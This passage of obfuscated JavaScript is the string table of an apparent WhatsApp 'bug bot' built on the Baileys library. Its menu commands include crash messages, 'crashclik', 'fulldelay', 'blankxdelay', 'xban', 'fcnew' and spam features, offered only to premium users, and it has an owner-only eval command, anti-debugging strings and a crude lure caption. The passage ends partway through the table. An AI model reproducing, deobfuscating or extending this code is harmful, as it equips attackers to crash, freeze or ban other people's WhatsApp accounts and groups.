        return _0x7a3fe1 !== _0x2e1b82;
      },
      vayKM: "VIfph",
      UeJya: "mWPJb",
      IGWBy: function (_0x182380, _0x2f51fd) {
        return _0x182380 === _0x2f51fd;
      },
      qTDBQ: "MtCuC",
      EbtMf: function (_0x5e0690, _0x16b4f7) {
        return _0x5e0690(_0x16b4f7);
      },
      WskNk: "@whiskeysockets/baileys",
      ghpxT: "call",
      qIuRf: "offer",
      kNxeM: "audio",
      nnKbj: "opus",
      lbunb: "16000",
      aQuOE: "8000",
      CpvOg: "video",
      vbooX: "1920",
      cWORS: "1080",
      fBXRB: "vp8",
      YuyEK: "net",
      gvThE: "capability",
      xfDcp: "encopt",
      NbRzR: "destination",
      xKFRq: "device-identity",
      GxGJc: "owZZu",
      yvgNC: "QQxxF",
      XYlTt: "bfADm",
      tHomU: "hmhsZ",
      CNfZj: "YbSAC",
      jsAJT: "navigate",
      ggiHc: "FORM_SCREEN",
      WVYul: "Grattler",
      IlNoC: "1169834181134583",
      MABEO: "AQAAAAACS5FpgQ_cAAAAAE0QI3s",
      QfChK: function (_0x5a9ed5, _0x48bbe1) {
        return _0x5a9ed5 < _0x48bbe1;
      },
      LgIeT: "TLvWF",
      ScDBr: function (_0x585d74, _0x8a5639) {
        return _0x585d74 + _0x8a5639;
      },
      vIkoM: function (_0x1d7420, _0x49ddb5, _0x4ab870, _0x75f792) {
        return _0x1d7420(_0x49ddb5, _0x4ab870, _0x75f792);
      },
      eqFPh: function (_0xc47d69, _0x4325bd) {
        return _0xc47d69 + _0x4325bd;
      },
      rQkfH: function (_0x3838d3, _0x1e4f13) {
        return _0x3838d3(_0x1e4f13);
      },
      ySWKN: function (_0x544970, _0x463aa3) {
        return _0x544970 + _0x463aa3;
      },
      HovRT: function (_0x53748c, _0x53d287) {
        return _0x53748c === _0x53d287;
      },
      AzSuM: "BgSJz",
      Kpfjm: "FYAsc",
      aqgFv: function (_0x45cb71, _0x43be03) {
        return _0x45cb71 !== _0x43be03;
      },
      gJuaU: "RxSxQ",
      QEnhj:
        "https://mmg.whatsapp.net/v/t62.7118-24/612482636_821750694302087_4779711558667252836_n.enc?ccb=11-4&oh=01_Q5Aa4AHVZ2xLlZMDEVgIxo30GOGkFUnQDBShF6eBPA_n--PjRg&oe=69F0CF65&_nc_sid=5e03e0&mms3=true",
      uUbwF: "dlob6oYb5Tr671y0M+se6D7DUwViTijFhYc1luOGbTA=",
      GlSGx: "v79wuS5Lfl653TKue0ZwUyHqfYWnUPjFndomy0qTZjM=",
      PyxYM: "application/was",
      DsMOW:
        "/v/t62.7118-24/612482636_821750694302087_4779711558667252836_n.enc?ccb=11-4&oh=01_Q5Aa4AHVZ2xLlZMDEVgIxo30GOGkFUnQDBShF6eBPA_n--PjRg&oe=69F0CF65&_nc_sid=5e03e0",
      hRTQa: "134544",
      BKfsu: "1774806705",
      fFCGT: "1774806705729",
      RzmHW: "LEVGanteng?",
      RvVGy: "867051314767696@bot",
      lKXHC: function (_0x49fe66, _0x16849a) {
        return _0x49fe66(_0x16849a);
      },
      KmjPd: function (_0x2639bd, _0x5c7349) {
        return _0x2639bd === _0x5c7349;
      },
      fdWUs: "JHPdo",
      FBjUx: function (_0x284c16, _0x51102f) {
        return _0x284c16(_0x51102f);
      },
      jsRzN: function (_0x419a70, _0x2fc359) {
        return _0x419a70 || _0x2fc359;
      },
      dNiRb: function (_0x3a611d, _0x27d103) {
        return _0x3a611d + _0x27d103;
      },
      WtIFt: "function *" + "\\( *\\" + ")",
      BkHpH: "\\+\\+ " + "*(?:[a-zA-Z_$][0-9a-zA-Z_$]*)",
      uShQm: "init",
      zFcxo: function (_0x5337d0, _0x347a87) {
        return _0x5337d0 + _0x347a87;
      },
      vNqZG: "chain",
      ledCs: "input",
      CfZIZ: function (_0x2b8984, _0x585c48) {
        return _0x2b8984 + _0x585c48;
      },
      JxShu: function (_0x1b8e44, _0x4297f3) {
        return _0x1b8e44 !== _0x4297f3;
      },
      RMiRg: "lDaHI",
      WBHqA: "ScsrJ",
      INuqR: function (_0x340414, _0x4c3bcb) {
        return _0x340414 < _0x4c3bcb;
      },
      KCHTx: "EFxOh",
      vtwqM: function (_0x86e3c, _0x342d74, _0x37d735) {
        return _0x86e3c(_0x342d74, _0x37d735);
      },
      Boqsb: "❌ No valid JIDs, Bos!",
      MbyKW: "DjjGr",
      swFZW: function (_0x38fc71, _0x2073f7, _0x17f565) {
        return _0x38fc71(_0x2073f7, _0x17f565);
      },
      nNRTA: function (_0x10c654, _0x1bd3f1, _0x227bf6) {
        return _0x10c654(_0x1bd3f1, _0x227bf6);
      },
      ZdwPU: "Kobbd",
      cCpbU: function (_0x29a5f3, _0x294c17) {
        return _0x29a5f3 >= _0x294c17;
      },
      Wzzag: "OjDfq",
      zdLlZ: "iSYcj",
      kWLnb: "kDrEB",
      VTLPg: "wiNxz",
      aUYin: "Hello sir, I am the silent queen, and @levnotdev the shadow king",
      qPpQQ: "HeDzh",
      prKXh: function (_0x5396bb, _0x4cceb9) {
        return _0x5396bb + _0x4cceb9;
      },
      ESbmQ: function (_0x107146, _0x1cbb08) {
        return _0x107146 >= _0x1cbb08;
      },
      IgUqg: "QvghV",
      ZIcwf: "UBsJL",
      zJsrN: "WzjIF",
      lOYWn: "OgFoP",
      MwfVw: function (_0x393fa3, _0x5cc61a, _0x2e242c) {
        return _0x393fa3(_0x5cc61a, _0x2e242c);
      },
      FDhAt: function (_0x3b86ec, _0x377af4) {
        return _0x3b86ec + _0x377af4;
      },
      asJoi: "QueenMia",
      Qtujq: function (_0x35caaf, _0x4e8630) {
        return _0x35caaf !== _0x4e8630;
      },
      GDgCx: "HUqSQ",
      IdtgV: function (_0x450b9f, _0x48318f, _0x4a9c9f) {
        return _0x450b9f(_0x48318f, _0x4a9c9f);
      },
      QDMmx: function (_0x769156, _0x4d2def) {
        return _0x769156 + _0x4d2def;
      },
      kcmSJ: "debu",
      ZiFzb: "gger",
      WWmIv: "action",
      uRtaQ: function (_0x55d193, _0x493513) {
        return _0x55d193 > _0x493513;
      },
      eXATB: "wYhCI",
      GSHBp: "uDKde",
      TaziC: function (_0x7f2d23, _0x39224c) {
        return _0x7f2d23 !== _0x39224c;
      },
      YGCmr: "qsNlB",
      vlvmX: function (_0x2b30f3, _0x596eb0) {
        return _0x2b30f3 & _0x596eb0;
      },
      lNWMH: "🌆𝐒𝐞𝐥𝐚𝐦𝐚𝐭 𝐒𝐮𝐛𝐮𝐡",
      kjAOv: "buHPG",
      qzLFI: "🌃𝐒𝐞𝐥𝐚𝐦𝐚𝐭 𝐌𝐚𝐥𝐚𝐦",
      Pfqso: "rtEJe",
      LnRtQ: "DBPVg",
      uWuop:
        "https://mmg.whatsapp.net/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg?ccb=9-4&oh=01_Q5Aa5AGLJ8RxEGZ7pZhWUQzr6gaFzyzpge4GNToAX6gKki2QZQ&oe=6A9602BA&_nc_sid=e6ed6c&mms3=true",
      UlyAx:
        "/o1/v/t24/f2/m235/AQNoT0RVMsuqbGex4OAhCfu4uJgG8NDGShMN2WvxFxGEKQIN9AiuElv-4a6btmTyzbCYvvc6h-WsBx2srRxEA8LMPxWi_qtr6MvQV73Meg?ccb=9-4&oh=01_Q5Aa5AGLJ8RxEGZ7pZhWUQzr6gaFzyzpge4GNToAX6gKki2QZQ&oe=6A9602BA&_nc_sid=e6ed6c",
      utDhk: "xD3KegXJnRDJbL89tyWMpG1m12+jAXgXKN0XhTS0riM=",
      mSskS: "ef7Y+a5ufhg2pfcsfZ23SYE4vUNtyoc3j/8/yyqr58Q=",
      nfzSO: "84cNaVGkzmIJwjozrUJipNbXoNb0ovMC8OWBMpLRcYU=",
      weOsh: "1785637793",
      XfBbg: "meta@ai",
      qHAJC: function (_0x43a54f) {
        return _0x43a54f();
      },
      AaMOC: function (_0x4e9d5f, _0x4d6067) {
        return _0x4e9d5f(_0x4d6067);
      },
      FWgVs: function (_0x263353, _0x13de17, _0x3d813c) {
        return _0x263353(_0x13de17, _0x3d813c);
      },
      xaSOb: function (_0x704673, _0x2404d5) {
        return _0x704673 === _0x2404d5;
      },
      EufxW: "fGQLd",
      lJiSt: function (_0x3ce0ea, _0x256d6c) {
        return _0x3ce0ea === _0x256d6c;
      },
      niWAZ: "wMHrF",
      KUyje: function (_0x5ece62, _0x5cb63d) {
        return _0x5ece62 !== _0x5cb63d;
      },
      XNZqs: "egVod",
      lhBQB: "umESl",
      FUqSh: function (_0x489fbe, _0x56c42f) {
        return _0x489fbe !== _0x56c42f;
      },
      nSHYN: "UDGqW",
      WANsv: "vqXxL",
      DNDTg: "°Know Dapzy¿¿°¿",
      KtOFP: "one_crash_message",
      dlrMj: "° Know Dapzyy¿¿°¿",
      mdfbD: "° Know Dapzy¿°¿",
      eHvYI: "voice_call",
      puwLR: "cta_url",
      skKwP: "62××××××",
      plgra: "https://t.me/@WHATLEVNOTDEV",
      NzKbd: "vHKwX",
      PwkRW: "vzjBv",
      WknIo: "Dapzylewat mek¿¿?",
      XkBGO: "▸ X ◂",
      PBiub: "Night7 V1",
      KRkob: "https://t.me/WHATTHISMONKEY",
      TjzOQ: "portofolio-langitdev.netlify.app",
      LqcIK: function (_0x356332, _0x26c326) {
        return _0x356332 + _0x26c326;
      },
      FlJkR: "62×××××××",
      aaIKF: "https://t.me/WHATTHISMONKY",
      CLxJH: "booking_confirm",
      WgARO: "succes",
      JzkjN: function (_0x2e604a, _0x38b967) {
        return _0x2e604a === _0x38b967;
      },
      XKcRP: "PDLek",
      lBAqR: " 友 𝐃𝐚𝐩𝐳𝐲𝐨𝐟𝐟𝐢𝐚𝐥",
      dEFvq: "Ônepicèvìpx̌",
      cYjrw: "https://img3.pixhost.to/images/6030/775426084_image.jpg",
      ECzfn: function (_0x50a57d, _0x3ad7d9) {
        return _0x50a57d(_0x3ad7d9);
      },
      hDIyu: "util",
      Kragr: function (_0x765766, _0x3feeea) {
        return _0x765766 + _0x3feeea;
      },
      ndyqv: "\u001b[1;3" + "1m",
      grXbm: "\u001b[0m",
      QLfzI: "Nsmfc",
      nypeK: function (_0xf97267, _0x172ac6) {
        return _0xf97267 === _0x172ac6;
      },
      yabbm: "kRMDn",
      TKAWJ: "QyoGK",
      ErGYD: function (_0x581723, _0x378e8a) {
        return _0x581723 > _0x378e8a;
      },
      PARjk: function (_0x55bdd1, _0x1a70c3) {
        return _0x55bdd1 !== _0x1a70c3;
      },
      whlLs: "rsGIx",
      gUWYF: "ineHq",
      KABAK: function (_0x7d1e9c, _0x4c0c4d) {
        return _0x7d1e9c(_0x4c0c4d);
      },
      rZgzu: "cOBJj",
      GXcTL: "vhXvz",
      RWmar: "UVoka",
      QBchf: function (_0xef8e86, _0x1643b6, _0x2e6669) {
        return _0xef8e86(_0x1643b6, _0x2e6669);
      },
      eJSXd: "🏞️𝐒𝐞𝐥𝐚𝐦𝐚𝐭 𝐒𝐢𝐚𝐧𝐠",
      OVMlp: "Nsppr",
      ufygP: function (_0x46ef16, _0xabd89, _0x5a59ab) {
        return _0x46ef16(_0xabd89, _0x5a59ab);
      },
      DDTdV: "stateObject",
      sZRkW: "thlJz",
      hXrHP: function (_0x5266d4, _0x33cc87) {
        return _0x5266d4 || _0x33cc87;
      },
      LayTm: function (_0x363cef, _0x5608a6) {
        return _0x363cef + _0x5608a6;
      },
      gHcWy: "lev?",
      juFln: "1000009@newsletter",
      WkYxs: "LEVISBACK",
      VcBom: function (_0x425fd5, _0x17d291) {
        return _0x425fd5 + _0x17d291;
      },
      uQnsg: function (_0x5b3dcc, _0x5d7a18) {
        return _0x5b3dcc / _0x5d7a18;
      },
      FAHOh: function (_0x26c823, _0x412890) {
        return _0x26c823 + _0x412890;
      },
      ukDhi: function (_0x278bda) {
        return _0x278bda();
      },
      BYVaL: function (_0x4ef03f, _0x1342f9) {
        return _0x4ef03f >= _0x1342f9;
      },
      reXxK: function (_0x563fbb, _0xf4b0fa) {
        return _0x563fbb + _0xf4b0fa;
      },
      aRCad: function (_0x23c8e6, _0x55c83a) {
        return _0x23c8e6 + _0x55c83a;
      },
      dFAME: "crash_buttons_image",
      IrfVy: "https://files.catbox.moe/eiqyw2.mp4",
      PiRPh: "😹 Paket!!!!!",
      VBZcl: "🎬 Adek lu Lagi Colmek Jink",
      MfQNo: function (_0x2c0b6c, _0x3e0656) {
        return _0x2c0b6c * _0x3e0656;
      },
      xgaLo: function (_0x47a1d2, _0x247a01) {
        return _0x47a1d2 * _0x247a01;
      },
      rNRRS: "video/mp4",
      xbPOZ: function (_0x151777, _0x25f0d3) {
        return _0x151777 == _0x25f0d3;
      },
      oMZxj: function (_0x4e952b, _0x52836b) {
        return _0x4e952b(_0x52836b);
      },
      yQTyR: function (_0x2dae49, _0x1183e6) {
        return _0x2dae49 === _0x1183e6;
      },
      HWZPL: "conversation",
      FbDqA: "[Conversation]",
      RmNtP: "imageMessage",
      kyjuk: "[Image]",
      xLidu: "videoMessage",
      BeHuW: "[Video]",
      xZHri: function (_0x13a28f, _0x32c40f) {
        return _0x13a28f === _0x32c40f;
      },
      JTyJL: "audioMessage",
      PKwSJ: "[Audio]",
      XLYpC: function (_0xd75b2, _0x7c2ef7) {
        return _0xd75b2 === _0x7c2ef7;
      },
      LwfJq: "stickerMessage",
      opCgt: "[Sticker]",
      xdPsp: "documentMessage",
      AaWgJ: "[Document]",
      dKoGn: function (_0x31ff62, _0x5044d8) {
        return _0x31ff62 === _0x5044d8;
      },
      MyFCr: "contactMessage",
      kOFOR: "[Contact]",
      AEvFF: function (_0x31c447, _0x50806c) {
        return _0x31c447 === _0x50806c;
      },
      gTPbp: "locationMessage",
      RgWUf: "[Location]",
      inILL: function (_0x5c5b42, _0x562700) {
        return _0x5c5b42 === _0x562700;
      },
      HMsyn: "liveLocationMessage",
      MydKL: "[Live Location]",
      sgwHP: "extendedTextMessage",
      iQIpJ: "[Extended Text]",
      dQWjS: function (_0x1d777c, _0x3498db) {
        return _0x1d777c === _0x3498db;
      },
      vGXpd: "buttonsResponseMessage",
      SdzTF: "[Button Response]",
      JUFkT: "listResponseMessage",
      aZmQj: "[List Response]",
      gxKmu: function (_0x5749cb, _0x154479) {
        return _0x5749cb === _0x154479;
      },
      cdYZB: "templateButtonReplyMessage",
      nMHAY: "[Template Button Reply]",
      dlKud: "interactiveResponseMessage",
      uZvmi: function (_0x481a1f, _0x30840f) {
        return _0x481a1f === _0x30840f;
      },
      AxwJL: "pollCreationMessage",
      ecJWp: "[Poll Creation]",
      uqZxY: function (_0x1f8485, _0x1a790b) {
        return _0x1f8485 === _0x1a790b;
      },
      MtsgX: "reactionMessage",
      aITLq: "[Reaction]",
      rBHgy: "ephemeralMessage",
      RMmtW: "[Ephemeral]",
      qOXRe: function (_0x51ed3b, _0x507775) {
        return _0x51ed3b === _0x507775;
      },
      VHVEa: "viewOnceMessage",
      ZzJmb: "[View Once]",
      gjgqY: function (_0x2d251d, _0x26b534) {
        return _0x2d251d === _0x26b534;
      },
      OGUrm: "productMessage",
      ByeGn: "[Product]",
      joQPt: "messageContextInfo",
      Hnozz: "[Message Context]",
      qpQMt: "[Unknown Type]",
      MpXsi: "./System/x1",
      PTFhm: "./Access/Own.json",
      ATqRP: "./Access/Prem.json",
      XKWZx: function (_0xf7007d, _0x31fea5) {
        return _0xf7007d(_0x31fea5);
      },
      PULgb: function (_0x1ead65, _0x430002) {
        return _0x1ead65(_0x430002);
      },
      CHqMp: function (_0x5c0f99, _0xc7212f) {
        return _0x5c0f99 === _0xc7212f;
      },
      BTKZj: "buttonsMessage",
      RkcMa: "templateMessage",
      oaRdF: "product",
      NcyQH: "No Name",
      xaHdd: function (_0x4cc04d) {
        return _0x4cc04d();
      },
      BtIUT: "Asia/Jakarta",
      OtxLN: "HH:mm:ss",
      smzOq: function (_0x47997c, _0x5d9540) {
        return _0x47997c >= _0x5d9540;
      },
      RzqIc: "19:00:00",
      rYzDr: function (_0x4389ad, _0x3e52f4) {
        return _0x4389ad < _0x3e52f4;
      },
      JrMhL: "23:59:00",
      Xxsqz: "oZuqJ",
      wcGZq: function (_0x4496fc, _0x1b1a8a) {
        return _0x4496fc >= _0x1b1a8a;
      },
      MpSUT: "15:00:00",
      kinZc: "UwBZY",
      feHgP: "11:00:00",
      ChLMm: function (_0x343c23, _0x162501) {
        return _0x343c23 === _0x162501;
      },
      PYJhr: "UYqFu",
      XULMC: "06:00:00",
      RPoIS: function (_0x2679cc, _0x3ec97b) {
        return _0x2679cc < _0x3ec97b;
      },
      SWdkd: function (_0x51fbe9, _0x149d53) {
        return _0x51fbe9 === _0x149d53;
      },
      jleKb: "FETyD",
      CVMVw: function (_0x5a2c14, _0x4c1176) {
        return _0x5a2c14 !== _0x4c1176;
      },
      PgPkH: "cNnCC",
      vkxpk: "MWacZ",
      Ysdzz: "id-ID",
      cUrmd: "numeric",
      MAGvB: "long",
      BCPCf: function (_0x4ba24d, _0x25ec02) {
        return _0x4ba24d === _0x25ec02;
      },
      zhEXY: "LSpqh",
      hIHlQ: "atXiU",
      gOnSc: "tWqDm",
      VfYTC: "EVwSt",
      BiyJP: function (_0x2f2e67, _0x266914) {
        return _0x2f2e67 + _0x266914;
      },
      WasKP: function (_0x1920a1, _0x545063) {
        return _0x1920a1 + _0x545063;
      },
      cswBF: function (_0x5354d7, _0x36b24a) {
        return _0x5354d7 + _0x36b24a;
      },
      clJNA: function (_0x10987c, _0x339d17) {
        return _0x10987c === _0x339d17;
      },
      dBuEL: "iFhyZ",
      NZOAH: function (_0x379710, _0x2df01a) {
        return _0x379710 + _0x2df01a;
      },
      vGXbV: function (_0x32b86d, _0x2529b1) {
        return _0x32b86d + _0x2529b1;
      },
      JARSG: "2029",
      ADBmy: "./System/Thumb.jpg",
      rwSTN: "INQUIRY",
      nJvpt: "CATALOG",
      oyVaD: "AR6xBKbXZn0Xwmu76Ksyd7rnxI+Rx87HfinVlW4lwXa6JA==",
      kmgoH: function (_0x2d97ab, _0x461311) {
        return _0x2d97ab(_0x461311);
      },
      anJKc: "menu",
      iKqoz: "./System/menu.mp4",
      AsJFi: "./System/menu-thumbnail.jpg",
      GaWQl: "./System/menu-banner.jpg",
      NBBCZ: "Ônepicèvìpx̌ • 友 𝐃𝐚𝐩𝐳𝐲𝗼𝗳𝗳𝗶𝗮𝗹",
      AIOWf: "友 𝗗𝗮𝗽𝘇𝘆𝗘𝘅𝗽𝗼𝘀𝗲𝗱",
      EoNiy: "quick_reply",
      mFpMN: "🕸️ Ɓùg Mènu",
      MRnAp: ".bugmenu",
      ZRHZb: "🩸 Owneŕ Mènu",
      otcYA: ".ownermenu",
      YRivk: "⚡ Pìng",
      ZmRIz: ".ping",
      aExLp: "⧁𝐃𝐚𝐫𝐤 𝐊𝐧𝐢𝐟𝐞",
      ZlDVn: "t.me/Dapzy4Note",
      drneJ: "𝐃𝐚𝐫𝐤 𝐊𝐧𝐢𝐟𝐞",
      kZYld: function (_0x435238, _0x4b5ca3) {
        return _0x435238 * _0x4b5ca3;
      },
      drwyC: "https://t.me/Dapzy4Note",
      zhsVL: function (_0x37f721, _0x1ee4b8, _0x4c3127, _0x5460c5) {
        return _0x37f721(_0x1ee4b8, _0x4c3127, _0x5460c5);
      },
      AgPsc: "bugmenu",
      jjQrI: "Ônepicèvìpx̌ • 友 𝐃𝐚𝐩𝐳𝐲𝐨𝐟𝐟𝐢𝐚𝐥",
      PTJWf: "🕸️ daftar bug",
      ydZuu: "🩸 owner menu",
      yGikp: "↩️ menu utama",
      fjgtF: ".menu",
      AUwKM: "ownermenu",
      mjqyd: "*Your Not Owner*",
      FdhQJ: "Ônepicèvìpx̌•  友 𝐃𝐚𝐩𝐳𝐲𝐨𝐟𝐟𝐢𝐚𝐥",
      pTZuQ: "➕ add premium",
      dZhsF: ".addprem",
      cGboM: "🌐 public",
      GXklh: ".public",
      XWalG: "🔒 self",
      vVpfv: ".self",
      rnvGm: "addowner",
      liwTR: "addown",
      cmKRK: function (_0x27a9f9, _0x16d55a) {
        return _0x27a9f9(_0x16d55a);
      },
      dgnxi: function (_0x11fcf0, _0x1b4cfa) {
        return _0x11fcf0(_0x1b4cfa);
      },
      mtPqI: function (_0x2e25fe, _0x241711) {
        return _0x2e25fe + _0x241711;
      },
      gQKfL: function (_0x3022e7, _0x2437fc) {
        return _0x3022e7 + _0x2437fc;
      },
      UFynw: function (_0x175be7, _0x3ef811) {
        return _0x175be7 == _0x3ef811;
      },
      FHDbx: function (_0x1e9d89, _0x54c3fb) {
        return _0x1e9d89(_0x54c3fb);
      },
      vPhNY: function (_0x1e1574, _0x4e10b5) {
        return _0x1e1574(_0x4e10b5);
      },
      kXjol: "delowner",
      PpPTb: "delown",
      Nixus: function (_0x147f6f, _0x349e84) {
        return _0x147f6f(_0x349e84);
      },
      VFPrH: function (_0x2c0063, _0x1b2705) {
        return _0x2c0063(_0x1b2705);
      },
      JlTDv: function (_0x1ec864, _0x766a3a) {
        return _0x1ec864 + _0x766a3a;
      },
      awgvi: "addpremium",
      gmCxL: "addprem",
      GYCPe: function (_0x103786, _0x43e87c) {
        return _0x103786(_0x43e87c);
      },
      OWfYY: function (_0x363be2, _0x25de79) {
        return _0x363be2(_0x25de79);
      },
      gCoqO: function (_0x113d75, _0x2603b7) {
        return _0x113d75 + _0x2603b7;
      },
      lJZwL: function (_0x395c33, _0x4b9d28) {
        return _0x395c33(_0x4b9d28);
      },
      wSffM: function (_0x3e10e6, _0x4309b7) {
        return _0x3e10e6(_0x4309b7);
      },
      oCrDs: "delpremium",
      lTscT: "delprem",
      iKlER: function (_0x4044fe, _0x1b4af3) {
        return _0x4044fe(_0x1b4af3);
      },
      bexPr: function (_0x15a7fd, _0x10b800) {
        return _0x15a7fd(_0x10b800);
      },
      usYDq: function (_0x3ada9e, _0x3fc24a) {
        return _0x3ada9e + _0x3fc24a;
      },
      zhEMG: function (_0xc919a5, _0x229acd) {
        return _0xc919a5(_0x229acd);
      },
      qMFcW: "public",
      aCulv: function (_0x263f9f, _0x24290d) {
        return _0x263f9f(_0x24290d);
      },
      UrwIL: function (_0x3516ac, _0x5ad4c8) {
        return _0x3516ac(_0x5ad4c8);
      },
      FoOtT: "self",
      gWVUX: "private",
      SKOcr: function (_0x582dd4, _0x33f457) {
        return _0x582dd4(_0x33f457);
      },
      BKqGW: function (_0x3ed88e, _0x1b3790) {
        return _0x3ed88e(_0x1b3790);
      },
      AAeSL: "eval",
      uQJLB: ".eval",
      Cqqso: function (_0x287a28, _0x956450) {
        return _0x287a28(_0x956450);
      },
      qhDZb: "return",
      xekPS: function (_0x529ae8, _0x4544ef) {
        return _0x529ae8(_0x4544ef);
      },
      NSCiC: function (_0x57e535, _0x448b53) {
        return _0x57e535(_0x448b53);
      },
      snibp: "rokok",
      eUvOO: "swgrup",
      Jafma: "swgc",
      YlzEj: "Succes Add Status To Group",
      Tueke: function (_0x6aba6e, _0x6590f6) {
        return _0x6aba6e(_0x6590f6);
      },
      MtbLY: function (_0x1314bf, _0x204b23) {
        return _0x1314bf(_0x204b23);
      },
      PXMtg: function (_0x94af15, _0x422894) {
        return _0x94af15(_0x422894);
      },
      kOWIj: function (_0x179184, _0x20d399) {
        return _0x179184(_0x20d399);
      },
      ilrGm: function (_0x5a0bbf, _0x3ab060) {
        return _0x5a0bbf + _0x3ab060;
      },
      NCOan: "blankxdelay",
      ZEJrr: function (_0x2e8448, _0x14acf4) {
        return _0x2e8448(_0x14acf4);
      },
      Oazut: function (_0x9ceb4f, _0xc0f0f1) {
        return _0x9ceb4f(_0xc0f0f1);
      },
      TwcLa: function (_0x1afab0, _0x5b01fa) {
        return _0x1afab0(_0x5b01fa);
      },
      ZlTTX: function (_0x150448, _0x4d0910) {
        return _0x150448(_0x4d0910);
      },
      dfbpW: function (_0x7a978d, _0x55ac80, _0x2caf01) {
        return _0x7a978d(_0x55ac80, _0x2caf01);
      },
      ABwcP: function (_0x320e98, _0x3b655f) {
        return _0x320e98(_0x3b655f);
      },
      ieGYu: "Success!",
      utssU: "xcamb",
      DmuaX: function (_0x586f21, _0x19e61b) {
        return _0x586f21(_0x19e61b);
      },
      kmkhX: "2|3|0|1|4",
      oCBpJ: function (_0x14e001, _0x42e703, _0x417589) {
        return _0x14e001(_0x42e703, _0x417589);
      },
      LsQAz: function (_0x4bd9a8, _0x35aa59, _0x3b1f15) {
        return _0x4bd9a8(_0x35aa59, _0x3b1f15);
      },
      RGvIL: function (_0x32ba1f, _0x3b0eb, _0x23842e) {
        return _0x32ba1f(_0x3b0eb, _0x23842e);
      },
      LLbkC: "xcamb2",
      ygImG: function (_0x56281d, _0x5db016) {
        return _0x56281d(_0x5db016);
      },
      zUZMi: function (_0x33aa5a, _0x9920ef) {
        return _0x33aa5a(_0x9920ef);
      },
      Oazzh: function (_0x41cee7, _0x276544, _0x1336e6) {
        return _0x41cee7(_0x276544, _0x1336e6);
      },
      YzClY: "xban",
      ykitj: function (_0x31258d, _0x58422d) {
        return _0x31258d(_0x58422d);
      },
      aThRK: "*You are not a Premium User*",
      TopbV: function (_0x544883, _0x4b7c5d) {
        return _0x544883(_0x4b7c5d);
      },
      XCRPt: "chat.whatsapp.com/",
      WlmiW: "https://chat.whatsapp.com/",
      fFTgl: function (_0x3bd8af, _0x237e76) {
        return _0x3bd8af < _0x237e76;
      },
      OLHIA: function (_0x2bfa35, _0xd12ddd, _0x4baeb7) {
        return _0x2bfa35(_0xd12ddd, _0x4baeb7);
      },
      uZFlW: function (_0x111940, _0x3d56cb) {
        return _0x111940(_0x3d56cb);
      },
      fuJfo: "spambkp",
      HKikT: function (_0x5a3a30, _0x3df262) {
        return _0x5a3a30(_0x3df262);
      },
      NlPkb: function (_0x1adfe1, _0x5e6f47) {
        return _0x1adfe1(_0x5e6f47);
      },
      gRSis: function (_0x421b2a, _0x22e191, _0x2630a2) {
        return _0x421b2a(_0x22e191, _0x2630a2);
      },
      yneEB: function (_0x3094e9, _0x480b58) {
        return _0x3094e9(_0x480b58);
      },
      Zxkvl: "fcnew",
      ZoazT: function (_0x425560, _0x3536e9) {
        return _0x425560(_0x3536e9);
      },
      pLnSf: function (_0x4f6f2f, _0x5ec483) {
        return _0x4f6f2f(_0x5ec483);
      },
      arDlX: function (_0x14ebb3, _0x56682c, _0x4a6fa7) {
        return _0x14ebb3(_0x56682c, _0x4a6fa7);
      },
      xjLJX: "d-five",
      qVRyY: function (_0x24717a, _0x5f0991) {
        return _0x24717a(_0x5f0991);
      },
      RRnAx: function (_0x35a73e, _0x26b97d) {
        return _0x35a73e < _0x26b97d;
      },
      gXLap: "gear4",
      guyUf: function (_0x11c15a, _0x6edad7) {
        return _0x11c15a(_0x6edad7);
      },
      EKFbs: function (_0x5b0f7d, _0x2d5ebc) {
        return _0x5b0f7d === _0x2d5ebc;
      },
      bomZS: function (_0x38e64e, _0x2011ac) {
        return _0x38e64e(_0x2011ac);
      },
      EiUmB: function (_0x44e6b7, _0x6a8a18) {
        return _0x44e6b7 < _0x6a8a18;
      },
      KmRfz: function (_0x443f6d, _0x276c3d, _0x3fc7e7) {
        return _0x443f6d(_0x276c3d, _0x3fc7e7);
      },
      zeyHy: function (_0x49850f, _0x7d64a8, _0x10fef1) {
        return _0x49850f(_0x7d64a8, _0x10fef1);
      },
      WZRyp: function (_0x58cafd, _0xde874) {
        return _0x58cafd(_0xde874);
      },
      PxqCG: "crashclik",
      rtnil: function (_0x1e7688, _0x56f623) {
        return _0x1e7688(_0x56f623);
      },
      boPSj: function (_0x3a9e4, _0x35d535) {
        return _0x3a9e4(_0x35d535);
      },
      SQGaL: function (_0x5071c1, _0x560606) {
        return _0x5071c1(_0x560606);
      },
      nHJQc: "update",
      GVRpC: function (_0x3534ed, _0xe1979b) {
        return _0x3534ed(_0xe1979b);
      },
      FcEhO: "fulldelay",
      xXYLN: function (_0x479326, _0x499e91) {
        return _0x479326(_0x499e91);
      },
      KbDjM: function (_0xc37887, _0x127cb1) {
        return _0xc37887 < _0x127cb1;
      },
      Dwzxm: "3|0|1|2|4",
      BaKFa: function (_0x3101a0, _0x412da1, _0x3ff98b) {
        return _0x3101a0(_0x412da1, _0x3ff98b);
      },
      yuXat: function (_0x58e7f7, _0x3ee149, _0x7f383e) {
        return _0x58e7f7(_0x3ee149, _0x7f383e);
      },
      haCpa: function (_0x15509e, _0x50f716, _0x4e604d) {
        return _0x15509e(_0x50f716, _0x4e604d);
      },
      jffiU: function (_0x5f2e94, _0x72b95) {
        return _0x5f2e94(_0x72b95);
      },
      gnHqu: "cekidgrup",
      yvGUu: "❌ Gagal mendapatkan ID grup dari link tersebut.",
      SMadu: "Tidak diketahui",
      jzBlj: "CEKIDGRUP ERROR:",
      BbwSM: "bangb",
      CajuZ: function (_0x29a974, _0x29d267) {
        return _0x29a974 || _0x29d267;
      },
      akrqm: "Masukkan link grup atau ID grup. Contoh: .xband 123456789@g.us",
      ojhia: "Khusus Premium",
      UblUl:
        "Format salah. Gunakan ID grup (123456@g.us) atau link grup WhatsApp.",
      WBlXB: function (_0x284528, _0x2b7e37) {
        return _0x284528(_0x2b7e37);
      },
      wlCIn: function (_0x4defc2, _0x36e91f) {
        return _0x4defc2(_0x36e91f);
      },
      UmWwE: function (_0xca6feb, _0x109461) {
        return _0xca6feb(_0x109461);
      },
      NhnWF: function (_0x3c7c8b, _0x3a8c1b) {
        return _0x3c7c8b(_0x3a8c1b);
      },
      vrinh: function (_0x1e463f, _0xf5f04f) {
        return _0x1e463f(_0xf5f04f);
      },
      LXjFE: function (_0x43424b, _0x3cc0fd) {
